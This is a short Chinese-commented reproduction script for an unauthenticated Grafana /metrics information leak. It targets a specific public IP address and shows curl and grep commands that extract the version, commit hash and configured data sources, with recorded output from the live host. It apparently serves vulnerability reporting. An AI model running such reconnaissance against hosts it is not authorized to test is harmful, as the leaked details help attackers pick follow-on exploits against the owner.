# Grafana /metrics 未授权信息泄露 —— 复现命令
# 前置：Grafana 公网可达，无需登录态；必须加 --noproxy '*'，否则本机 HTTP 代理污染结论

TARGET=37.27.187.195
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# 1) 直取指标（落盘再 grep，勿直接管道到终端）
curl -sk --noproxy '*' -A "$UA" -o /tmp/gm.txt -w 'HTTP=%{http_code} SIZE=%{size_download}\n' https://$TARGET/metrics

# 2) 版本 / commit
grep -o 'grafana_build_info{[^}]*}' /tmp/gm.txt

# 3) 已配置数据源清单
grep -o 'datasource="[^"]*"' /tmp/gm.txt | sort -u
grep -o 'datasource_type="[^"]*"' /tmp/gm.txt | sort -u

# 4) 对照：确认 /api/* 是 401，只有 /metrics 匿名放行
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/api/health   -> %{http_code}\n' https://$TARGET/api/health
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/api/datasources -> %{http_code}\n' https://$TARGET/api/datasources

# 本条实测回显（脱敏后）：
#   HTTP=200 SIZE=685206
#   grafana_build_info{branch="HEAD",edition="oss",goversion="go1.23.1",revision="b58701869e1a11b696010a6f28bd96b68a2cf0d0",version="11.4.0"} 1
#   grafana_datasource_request_duration_seconds_bucket{code="200",datasource="Loki",datasource_type="loki",...}
#   /api/health -> 401 ; /api/datasources -> 401
